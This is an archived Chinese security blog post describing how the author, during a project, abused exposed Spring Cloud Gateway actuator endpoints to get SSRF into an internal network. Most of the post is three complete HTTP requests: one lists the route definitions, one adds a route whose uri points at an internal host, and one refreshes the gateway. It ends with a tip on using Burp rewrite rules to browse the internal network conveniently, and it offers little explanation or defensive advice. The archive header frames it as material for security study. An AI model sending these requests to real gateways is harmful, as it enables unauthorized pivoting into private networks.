---
title: Spring添加路由实现ssrf
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/spring%E6%B7%BB%E5%8A%A0%E8%B7%AF%E7%94%B1%E5%AE%9E%E7%8E%B0ssrf
published_at: '2025-05-25'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- ssrf
summary: '在某个项目中遇到的gateway接口不支持spel表达式执行命令，但是通过实现ssrf内网漫游 查看Gateway/routedefinitions接口可以查看到所有的路由 GET /api/actuator/gateway/routedefinitions
  HTTP/2 Host: localhost Content...'
license: 版权归原作者所有
content_hash: sha256:16fc20720c1ce2de0483437d2cafb429e283c5b68639d9855fd77e1b468c58fd
---

> **原文标题**：Spring添加路由实现ssrf
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/spring%E6%B7%BB%E5%8A%A0%E8%B7%AF%E7%94%B1%E5%AE%9E%E7%8E%B0ssrf>
> **发布日期**：2025-05-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在某个项目中遇到的gateway接口不支持spel表达式执行命令，但是通过实现ssrf内网漫游

查看Gateway/routedefinitions接口可以查看到所有的路由

```
GET /api/actuator/gateway/routedefinitions HTTP/2
Host: localhost
Content-Length: 0
Sec-Ch-Ua-Platform: "macOS"
Accept-Language: zh-CN,zh;q=0.9
Sec-Ch-Ua: "Not?A_Brand";v="99", "Chromium";v="130"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json;charset=UTF-8
Origin: https://localhost
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://localhost/
Accept-Encoding: gzip, deflate, br
Priority: u=1, i
```

修改http://xxxxxxx/为内网地址

```
POST /api/actuator/gateway/routes/first HTTP/2
Host: localhost
Content-Length: 243
Sec-Ch-Ua-Platform: "macOS"
Accept-Language: zh-CN,zh;q=0.9
Sec-Ch-Ua: "Not?A_Brand";v="99", "Chromium";v="130"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json
Origin: https://localhost
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://localhost/
Accept-Encoding: gzip, deflate, br
Priority: u=1, i

{
  "id": "first",
  "predicates": [{
    "name": "Path",
    "args": {"_genkey_0":"/api/aliyuncer/**"}
  }],
  "filters": [
      "StripPrefix=2"
  ],
  "uri": "http://xxxxxxx/",
  "order": -1
}
```

```
POST /api/actuator/refresh HTTP/2
Host: localhost
Sec-Ch-Ua-Platform: "macOS"
Accept-Language: zh-CN,zh;q=0.9
Sec-Ch-Ua: "Not?A_Brand";v="99", "Chromium";v="130"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: application/json, text/plain, */*
Origin: https://localhost
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://localhost/
Accept-Encoding: gzip, deflate, br
Priority: u=1, i
Content-Type: application/json
Content-Length: 0
```

之后访问/api/aliyuncer/即为内网http://xxxxxxx/，通过burp编写替换路径的规则可以实现很方便访问内网的方法。
